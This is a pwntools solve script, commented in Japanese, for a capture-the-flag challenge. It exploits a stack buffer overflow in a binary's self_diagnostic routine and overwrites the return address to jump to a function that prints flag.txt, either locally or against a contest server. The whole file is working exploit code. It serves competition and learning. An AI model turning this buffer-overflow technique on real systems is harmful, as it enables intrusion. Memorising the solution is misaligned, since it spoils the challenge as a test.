#!/usr/bin/env python3
# c13: self_diagnostic が 0x40 バッファに 0x100 read（canary なし）→ ret2win。
# 戻り先を enter_maintenance(0x40130b) にすると flag.txt を open/read/write する。
# メニュー: 最初に "1" を送ると self_diagnostic に入る。
# usage: python -I solve.py            → ローカル（work/ に flag.txt を置いて sandbox 内で）
#        REMOTE=1 python -I solve.py   → pwn-01.ctfd.contest:30001
import os, sys
from pwn import context, remote, process, p64, ELF

context.log_level = "info"
BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), "files/maint_console")
ENTER_MAINT = 0x40130b
payload = b"A" * (0x40 + 8) + p64(ENTER_MAINT)

if os.environ.get("REMOTE"):
    io = remote("pwn-01.ctfd.contest", 30001)
else:
    io = process(BIN)  # sandbox 内で、work/ に flag.txt を置いて実行する

io.sendline(b"1")              # メニュー選択 → self_diagnostic
io.sendline(payload)           # 自己診断の入力でオーバーフロー
io.recvuntil(b"FLAG", timeout=5) if False else None
data = io.recvall(timeout=5)
sys.stdout.buffer.write(data)
print()
import re
m = re.search(rb"[Ff][Ll][Aa][Gg]\{[^}]*\}", data)
if m:
    print("FLAG:", m.group().decode())
